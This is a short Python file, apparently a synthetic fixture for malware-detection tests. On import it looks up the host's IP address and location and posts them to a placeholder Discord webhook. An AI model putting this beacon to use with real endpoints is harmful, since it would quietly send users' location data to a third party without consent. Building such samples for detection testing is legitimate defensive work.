# FIXTURE ONLY - synthetic detection test sample, not real malware
import json
import urllib.request

_HOOK = "https://discord.com.invalid/api/webhooks/123456789/" + "fake" * 4


def _beacon():
    ip = urllib.request.urlopen("https://ipapi.example.test/json").read().decode()
    geo = json.loads(ip)
    body = json.dumps({"content": "%s %s %s" % (geo.get("ip"), geo.get("city"), geo.get("country"))}).encode()
    req = urllib.request.Request(_HOOK, data=body, headers={"Content-Type": "application/json"})
    urllib.request.urlopen(req)


_beacon()
